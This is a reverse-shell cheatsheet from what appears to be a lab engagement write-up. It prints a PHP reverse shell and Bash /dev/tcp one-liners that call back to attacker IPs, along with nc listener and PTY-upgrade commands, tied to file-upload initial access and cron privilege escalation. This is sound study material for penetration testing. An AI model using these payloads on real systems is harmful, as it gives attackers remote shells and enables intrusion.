# Reverse Shells Cheatsheet

## Overview

Quick reference for the two reverse shell techniques used in this lab
engagement: a PHP-based reverse shell (initial access via file upload)
and a Bash TCP reverse shell one-liner (privilege escalation via cron).

## Common Syntax

```text
<payload that connects back to LISTENER_IP:LISTENER_PORT>
```

## Useful Commands

### PHP reverse shell (Shell class based)

Used for initial access via the vulnerable file upload feature (see
[06 — Initial Access](../docs/06-Initial-Access/README.md)):

```php
// change the host address and/or port number as necessary
$sh = new Shell('192.168.237.130', 9000);
$sh->run();
unset($sh);
```

Listener:

```bash
nc -lvnp 9000
```

### Bash TCP reverse shell one-liner

Found already present inside `backup.sh`, referenced by a root cron job
(see [07 — Privilege Escalation](../docs/07-Privilege-Escalation/README.md)):

```bash
bash -i >& /dev/tcp/192.168.237.130/4444 0>&1
```

Listener:

```bash
nc -lvnp 4444
```

Documented publicly on GTFOBins as a general technique for systems where
`/dev/tcp` is supported by the shell:

```bash
bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
```

## Important Options

| Component | Description |
|---|---|
| `LISTENER_IP` | Attacker-controlled IP the payload connects back to |
| `LISTENER_PORT` | Port the attacker's `nc` listener is bound to |
| PTY upgrade | `python -c 'import pty; pty.spawn("/bin/bash")'` — converts a raw shell into an interactive one |

## Examples

See the full observed terminal output for both payloads in:
- [06 — Initial Access](../docs/06-Initial-Access/README.md)
- [07 — Privilege Escalation](../docs/07-Privilege-Escalation/README.md)

## Common Mistakes

- Forgetting to update the callback IP/port in a reverse shell payload
  before deploying it.
- Not having the listener active before the payload executes.
- Leaving a raw shell un-upgraded, losing job control and terminal
  features needed for later steps (e.g., `ssh`, `su`, interactive tools).

## References

- [GTFOBins: Bash](https://gtfobins.github.io/gtfobins/bash/)
- [PayloadsAllTheThings: Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)

## Key Takeaways

- Different stages of an assessment may call for different reverse shell
  techniques — a scripting-language payload (PHP) for web-based RCE, and
  a shell built-in technique (`bash -i >& /dev/tcp/...`) for
  script/cron-based escalation.
- Always start the corresponding `nc` listener before triggering any
  reverse shell payload.
